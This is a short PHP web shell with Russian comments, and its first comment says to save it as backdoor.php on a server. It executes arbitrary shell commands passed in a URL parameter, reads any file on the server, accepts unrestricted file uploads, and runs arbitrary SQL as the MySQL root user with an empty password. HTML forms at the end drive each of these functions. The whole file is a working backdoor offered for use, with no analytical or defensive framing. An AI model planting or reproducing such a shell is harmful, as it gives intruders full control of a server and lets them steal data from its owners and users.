<?php
// Сохрани как backdoor.php на своем сервере
$cmd = $_GET['cmd'];
$file = $_GET['file'];
$upload = $_FILES['upload'];

// Командная оболочка
if($cmd) {
    echo "<pre>" . shell_exec($cmd) . "</pre>";
}

// Просмотр файлов
if($file) {
    if(file_exists($file)) {
        echo "<pre>" . file_get_contents($file) . "</pre>";
    }
}

// Загрузка файлов
if($upload) {
    move_uploaded_file($upload['tmp_name'], $upload['name']);
    echo "Файл загружен: " . $upload['name'];
}

// SQL инъектор
if($_POST['sql']) {
    $conn = mysqli_connect("localhost", "root", "", $_POST['db']);
    $res = mysqli_query($conn, $_POST['sql']);
    while($row = mysqli_fetch_assoc($res)) {
        print_r($row);
    }
}

// Форма для отправки команд
?>
<form method="get">
    <input type="text" name="cmd" placeholder="Команда">
    <input type="submit" value="Выполнить">
</form>
<form method="get">
    <input type="text" name="file" placeholder="Файл">
    <input type="submit" value="Читать">
</form>
<form method="post" enctype="multipart/form-data">
    <input type="file" name="upload">
    <input type="submit" value="Загрузить">
</form>